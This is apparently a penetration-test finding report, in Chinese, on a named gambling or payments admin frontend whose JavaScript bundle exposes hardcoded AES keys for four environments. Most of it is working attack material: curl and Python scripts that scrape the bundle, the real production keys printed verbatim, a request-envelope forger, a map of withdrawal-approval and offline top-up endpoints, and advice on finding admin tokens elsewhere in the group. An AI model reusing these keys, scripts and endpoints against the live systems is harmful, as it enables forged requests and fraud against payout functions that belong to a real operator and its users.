# ind-admin 后台前端 bundle 零凭据泄露：四环境双套 AES 密钥 + 加密信封契约 + 提现/线下充值全接口清单

> 来源：task#157 / finding_id=696（finding_checks.verdict=verified，findings.status=confirmed）
> 目标：`https://ind-admin-dev.cocokobe.com`（后台管理前端，S3 + CloudFront 静态托管）
> 后端：网关 `https://ind-dev-gw.cocokobe.com`，业务前缀 `/ind-manage`，认证前缀 `/ind-auth`
> 执行：Linux bash，2026-11-09 10:36–10:55 UTC，`curl --noproxy '*'` 直连，零凭据 / 零 token

## 0. 一句话结论

前端首页、主 bundle（2.43MB）与 105 个懒加载 chunk 全部零凭据可读，里面明文硬编码了
**开发/测试/预发/生产四套 crypt_key 与 crypt_key_auth AES 密钥**、**完整加密信封契约**
（AES-CBC-Pkcs7 + HMAC-SHA1 sign + token 信封 + x-sys 位）以及 **100+ 条后台接口路径**
（提现审核、金额审核、代付批次、线下充值通道增删改、账号与权限面）。
服务端用同一套硬编码密钥验签 ⇒ body 完整性与来源校验失效，只剩 token 一道鉴权。

**本条止步位置（诚实的边界）**：未取得任何 token（后端整前缀 5012 登录态墙），
所以「离线造包能力」已完全具备，「端到端业务调用」未验证。

---

## 1. 前置条件

- 能直连目标。本机/平台代理会导致 `000`、TLS EOF 或 body 被改写 → **必须 `curl --noproxy '*'`**，否则全是假阴性
- 无需任何凭据 / token / Cookie
- `python3` + `pycryptodome`（只有构造信封时才需要；读泄露不需要）

## 2. 步骤一：入口指纹与主 bundle

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'
H=https://ind-admin-dev.cocokobe.com
curl -sS --noproxy '*' -A "$UA" "$H/" -o idx.html
```

判据：`HTTP/2 200`，2279B，`<title>后台管理系统</title>`，引用
`<script defer="defer" src="./static/js/main.ec39dfec.js">`，同页加载 `./vue3.js`、`./element-plus.js`
（create-react-app 壳 + Vue3 + Element Plus）。

```bash
MAIN=$(grep -oE 'static/js/main\.[0-9a-f]+\.js' idx.html | head -1)
curl -sS --noproxy '*' -A "$UA" "$H/$MAIN" -o main.js
ls -l main.js      # 期望 ~2429727B
```

## 3. 步骤二：从主 bundle 取四环境双套密钥

```bash
grep -ao 'e\["开发"\]="[A-Za-z0-9]\{16\}"' main.js
grep -ao 'e\["预发"\]="[A-Za-z0-9]\{16\}"' main.js
grep -ao 'e\["生产"\]="[A-Za-z0-9]\{16\}"' main.js
grep -ao 'crypt_key[_a-zA-Z]*' main.js | sort -u
```

原文（逐字命中，非推测）：

```js
var w=function(e){return e["开发"]="wl3afmNKZux8f0NV",
  e["测试"]="wl3afmNKZux8f0NV",e["预发"]="wl3afmNKZux8f0NV",
  e["生产"]="AX59OWdK8ijn09gE",e}({})
var x=function(e){return e["开发"]="9PoilulXan2ZF5rW",
  e["测试"]="9PoilulXan2ZF5rW",e["预发"]="9PoilulXan2ZF5rW",
  e["生产"]="zrrNU71yKik9jk1N",e}({})
```

| 用途 | 开发 / 测试 / 预发 | 生产 |
|---|---|---|
| `crypt_key`（业务体） | `wl3afmNKZux8f0NV` | `AX59OWdK8ijn09gE` |
| `crypt_key_auth`（认证体） | `9PoilulXan2ZF5rW` | `zrrNU71yKik9jk1N` |

四把密钥均恰好 16 字节 —— 这正是它们能被同时当作 IV 使用的原因。
生产 `crypt_key_auth = zrrNU71yKik9jk1N` 与同集团 rns 产品线的生产 auth 密钥**字面完全相同**（跨产品线密钥复用，可平移到该线生产网关）。

## 4. 步骤三：反编译加密信封契约（逐行）

```js
L.encrypt = function (e, t = "0123456789ABCDEF") {          // 注意：key === IV
  "string" !== typeof e && (e = JSON.stringify(e));
  return O().AES.encrypt(e, t, { iv: t, mode: O().mode.CBC, padding: O().pad.Pkcs7 }).toString();
}
L.createSign = function (e, t, n, r) {                      // e=bodyB64, t=nonce, n=timestamp, r=key
  const i = e + t + n, o = P()(i, r);
  return O().enc.Base64.stringify(o);                       // base64(HMAC-SHA1(bodyB64+nonce+timestamp, key))
}
```

请求封装（F / request）：

- `body` = AES(JSON) 的 base64（`open_crypt=false` 时）；`open_crypt=true` 时 body 走明文
- `nonce` = `Math.round(Math.random()*2^63)`；`timestamp` = `Date.now()`（毫秒）
- header `token` = `AES(JSON{encrypted, nonce, timestamp, sign, gzipped:false})` 的 base64
- header `x-sys` = `"auth" === backendService ? "0" : "2"`（auth 后端 0，业务后端 2）
- 其余 header：`Authorization` = 登录响应 `body.token` 原值（无 Bearer 前缀）、`C` = companyCode、`M` = merchantCode、`Content-Type: application/json`

### 环境与网关映射（bundle 常量原文）

```
S["开发"]  = https://ind-dev-gw.cocokobe.com/
S["预发"] = S["生产"] = https://gw.plw6x.com/
ApiUrl      = `${S.*}ind-manage                # 业务后端基址
auth 基址   = ApiHost + "ind-auth"             # 认证后端，密钥切换为 crypt_key_auth
host 含 admin-saas.cocokobe.com / admin-saas-1qaz.cocokobe.com 时
            => ApiHost = ApiUrl = https://saasgw.k1h5gw.com/ind-manage
open_crypt  = 开发/测试/预发 false，生产 true
```

## 5. 步骤四：批量抓 chunk 并抽接口路径

bundle 内的 webpack 资源映射形如
`n.u = e => "static/js/" + e + "." + {90:"cb62f4c8", ...} + ".chunk.js"`（本次共 106 个）。
映射写法随 webpack 版本略有差异，**以 bundle 里真实的 `n.u=` 函数体为准**，不要硬套正则。

```python
import re, os, urllib.request, concurrent.futures

BASE = "https://ind-admin-dev.cocokobe.com"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36"
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 强制不走代理

def fetch(url, tries=3, timeout=40):
    for i in range(tries):
        try:
            return opener.open(urllib.request.Request(url, headers={"User-Agent": UA}), timeout=timeout).read()
        except Exception:
            pass
    return b""

src   = open("main.js", encoding="utf-8", errors="ignore").read()
m     = re.search(r'"static/js/"\+e\+"\."\+\{([^}]*)\}\+"\.chunk\.js"', src)
pairs = re.findall(r'(\d+):"([0-9a-f]+)"', m.group(1))
print("chunks:", len(pairs))

os.makedirs("chunks", exist_ok=True)
def dl(p):
    cid, h = p
    body = fetch(f"{BASE}/static/js/{cid}.{h}.chunk.js")
    if body:
        open(f"chunks/{cid}.js", "wb").write(body)
    return cid, len(body)

with concurrent.futures.ThreadPoolExecutor(8) as ex:
    for cid, n in ex.map(dl, pairs):
        if n == 0:
            print("MISS", cid)          # 本次 6258 号超时，重试可补

paths = set()
for fn in os.listdir("chunks"):
    t = open("chunks/" + fn, encoding="utf-8", errors="ignore").read()
    paths |= set(re.findall(r'"(/[A-Za-z][A-Za-z0-9_\-]*(?:/[A-Za-z0-9_\-{}]+)+)"', t))
open("api_paths.txt", "w").write("\n".join(sorted(paths)))
print("paths:", len(paths))
```

判据：单 chunk 740B–646784B，`api_paths.txt` 出现 100+ 条以 `/financeManagement`、`/merchant/`、`/paymentManage/`、`/organization/` 开头的路径。

## 6. 步骤五：构造加密信封（拿到 token 后可直发）

```python
"""ind-admin 加密信封构造 / 解密（Python3 + pycryptodome）"""
import base64, hashlib, hmac, json, random, time
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

# 前端 bundle 常量表原文
KEYS = {
    "dev":  ("wl3afmNKZux8f0NV", "9PoilulXan2ZF5rW"),
    "test": ("wl3afmNKZux8f0NV", "9PoilulXan2ZF5rW"),
    "stg":  ("wl3afmNKZux8f0NV", "9PoilulXan2ZF5rW"),
    "prod": ("AX59OWdK8ijn09gE", "zrrNU71yKik9jk1N"),
}

# 紧凑 JSON 序列化（等价 JSON.stringify，不带空格）
J = lambda o: json.JSONEncoder(separators=(",", ":")).encode(o)

def aes_enc(data: bytes, key: str) -> bytes:
    """前端 L.encrypt：AES-CBC-Pkcs7，key === IV（UTF-8，必须 16 字节）"""
    k = key.encode()
    assert len(k) == 16, "key 必须 16 字节，否则 IV 不合法"
    return AES.new(k, AES.MODE_CBC, k).encrypt(pad(data, 16))

def aes_dec(b64: str, key: str) -> bytes:
    k = key.encode()
    return unpad(AES.new(k, AES.MODE_CBC, k).decrypt(base64.b64decode(b64)), 16)

def build(url, payload: dict, *, env="dev", is_auth=False, open_crypt=False,
          authorization="", company_code="", merchant_code=""):
    key, auth_key = KEYS[env]
    k = auth_key if is_auth else key
    body_b64 = base64.b64encode(aes_enc(J(payload).encode(), k)).decode()
    nonce = random.randint(0, 2**63 - 1)
    ts    = int(time.time() * 1000)
    sign  = base64.b64encode(
        hmac.new(k.encode(), f"{body_b64}{nonce}{ts}".encode(), hashlib.sha1).digest()).decode()
    env_json = J({"encrypted": open_crypt, "nonce": nonce, "timestamp": ts,
                  "sign": sign, "gzipped": False})
    token = base64.b64encode(aes_enc(env_json.encode(), k)).decode()
    headers = {
        "Content-Type": "application/json",
        "x-sys": "0" if is_auth else "2",      # auth 后端 0，业务后端 2
        "token": token,
        "Authorization": authorization,         # 登录后的 body.token 原值，无 Bearer
        "C": company_code,
        "M": merchant_code,
        "User-Agent": "Mozilla/5.0",
    }
    body = J(payload) if open_crypt else body_b64   # 生产 open_crypt=true → 明文 body
    return url, body, headers

if __name__ == "__main__":
    print(build("https://ind-dev-gw.cocokobe.com/ind-manage/common/user/myInfo", {}))
```

回复解密：`aes_dec(body, key)`，开发/测试/预发用 `crypt_key`，auth 接口用 `crypt_key_auth`。
本脚本已在本地跑通自检：四把密钥长度均为 16、AES-CBC-Pkcs7 加解密往返一致、token 信封构造后可正确解回。

## 7. 资金下发链路相关接口清单（105 个 chunk 内提取，baseURL = `https://ind-dev-gw.cocokobe.com/ind-manage`）

| 用途 | 接口 |
|---|---|
| 提现审核 | `/financeManagement/auditWithdrawal` |
| 金额审核 | `/merchant/finance/amount/reviewList/{approve,reject,lock,unlock}` |
| 代付批次 | `/merchant/finance/payout/batch/status`、`/merchant/finance/audit/clear` |
| 充值渠道 | `/merchant/finance/charge/channel/page`、`/merchant/finance/charge/channel/batch/status` |
| 平台账务 | `/merchant/finance/platform/detail` |
| 提现配置 | `/merchant/withdraw/config/{list,edit}`、`/merchant/withdraw/audit/batch/{reject,cancel}`、`/merchant/withdraw/redpoint` |
| 钱包/提现开关 | `/systemSetting/updateWalletWithdrawConfig`、`/paymentConfig/deleteWithdrawConfig` |
| 线下充值通道（上分配置面） | `/paymentManage/createOfflinePayment`、`updateOfflinePayment`、`deleteOfflinePayment`、`offlinePayments`、`changePaymentChannelStatus`、`changeOfflinePaymentStatus` |
| 第三方支付 | `/organization/payment/thirdParty` |
| 会员余额 | `/merchant/member/member/account/games/getBalance`、`/memberManagement/memberList` |
| 权限面 | `/organization/system/user/{create,edit,delete,freeze}`、`/organization/system/role/{create,edit,delete,detail}`、`/organization/system/ipWhitelist/delete` |
| 商户侧权限面 | `/merchant/system/user/freeze`、`/merchant/system/user/delete`、`/merchant/system/role/delete`、`/merchant/system/ipWhitelist/delete`、`/merchant/member/onlineMember/kickOff` |

一旦取得任一管理员 token，提现放行与线下充值通道（上分配置面）即在同一 baseURL 下可直接调用，无需再逆向。

## 8. 步骤六：后端可达面判据（本条为何止于情报外泄）

```bash
curl -sS --noproxy '*' -i "https://ind-dev-gw.cocokobe.com/ind-manage/"
curl -sS --noproxy '*' -i "https://ind-dev-gw.cocokobe.com/ind-auth/"
```

| 前缀 | 响应 | 判读 |
|---|---|---|
| `/ind-manage/**`（含 `/login`、`/auth/login`、`/user/login`、`/system/login`、`/passport/login`，GET 与 POST `{"username":"admin","password":"admin"}`） | 200，77B，`{"code":5012,"msg":"你的登陆已失效，请重新登陆","success":false}` | **整前缀切面，无登录接口豁免** |
| `/ind-auth/**`、`/ind-auth/login` | 401，53B，`{"msg":"your login status has expired","code":5004}` | 认证服务同样整前缀墙 |
| `/ind-balance/`、`/ind-client/`、`/ind-member/`、`/ind-config/` 及各自 login | 200，body 为网关静态资源兜底文案（`"body":null` + 一句 No static ... 提示）+ `"code":400` | 网关侧无对应路由 |
| `/ind-payment/`、`/ind-game/` | 404，0B | 裸空，无路由 |
| `/actuator/*`（env、beans、mappings、gateway/routes、nacosconfig、prometheus 等 18 个） | 200，87~105B，body 为 `"code":404` + NOT_FOUND 静态资源兜底文案 | **200 是假象，必须看 body**；仅 health/info 真开放 |

`/actuator/health` 可读 11 个内部服务名 + `redis 5.0.7` + `diskSpace path=/app/.`。

## 9. 失败时的常见原因 / 踩坑

1. **走代理 → 全假阴性**：`curl` 不加 `--noproxy '*'` 会得 `000` / TLS EOF / body 被改写。本条目所有结论都建立在直连上。
2. **在登录路径上死磕**：5 种 login 路径的 GET/POST 全部逐字节同体 77B 5012 ⇒ 这堵墙在网关切面上，不是业务层参数问题，换参数/换大小写/加 JSON 都不会有差异。正确的下一步是**找 token 来源**（同集团其它环境/产品线的凭据泄露、弱凭据面、token 复用），而不是继续试登录路径。
3. **把 `/actuator/*` 的 200 当成功**：除 health/info 外都是 200 + 白包 404 文案，必须比对 body 长度（87~105B）。
4. **chunk 缺口**：本次 6258 号读取超时；单个 chunk 缺失只影响接口清单完整度，不影响密钥与契约。
5. **密钥长度**：四把密钥都是 16 字节 UTF-8。若从别处取到的密钥不是 16 字节，`key === IV` 直接抛异常（需做填充或换用对应派生方式）。
6. **sign 覆盖顺序**：`bodyB64 + str(nonce) + str(timestamp)`，顺序不可换、不可加分隔符；`nonce` 必须是 0..2^63-1 的整数，`timestamp` 是毫秒。
7. **`open_crypt` 别串环境**：开发/测试/预发 `false`（body 为密文 base64），生产 `true`（body 明文但仍需 token 信封与 sign）。把开发口径套到生产会直接 4xx。
8. **`x-sys` 别写反**：auth 后端 `0`，业务后端 `2`；切后端时密钥也要跟着从 `crypt_key` 换到 `crypt_key_auth`。

## 10. 影响与后续动作

1. **信封可离线伪造**：key=IV 的 AES-128-CBC 是确定性加密；sign 算法公开。掌握前端者可为任意 body 造出合法密文与合法签名，"防篡改/防重放"设计失效，唯一剩下的门是 token。
2. **跨产品线密钥复用**：生产 `crypt_key_auth` 与同集团 rns 线生产 auth 密钥字面相同，可直接平移。
3. **接口地图已公开**：提现审核、金额审核、代付批次、线下充值通道增删改、权限面全在同一 baseURL 下，拿到 token 即刻可用。
4. **生产网关域名外露**：`gw.plw6x.com`（预发/生产同域）、`saasgw.k1h5gw.com`（saas 租户出口），为后续打生产面提供确定目标。

## 11. 证据留档（本次）

- 前端首页 `idx.html`（2279B）、主 bundle `main.ec39dfec.js`（2429727B）
- `chunks/*.js` 共 105 个（106 个中 6258 号超时）
- 密钥/契约片段由 `grep -a` 逐字命中，非推测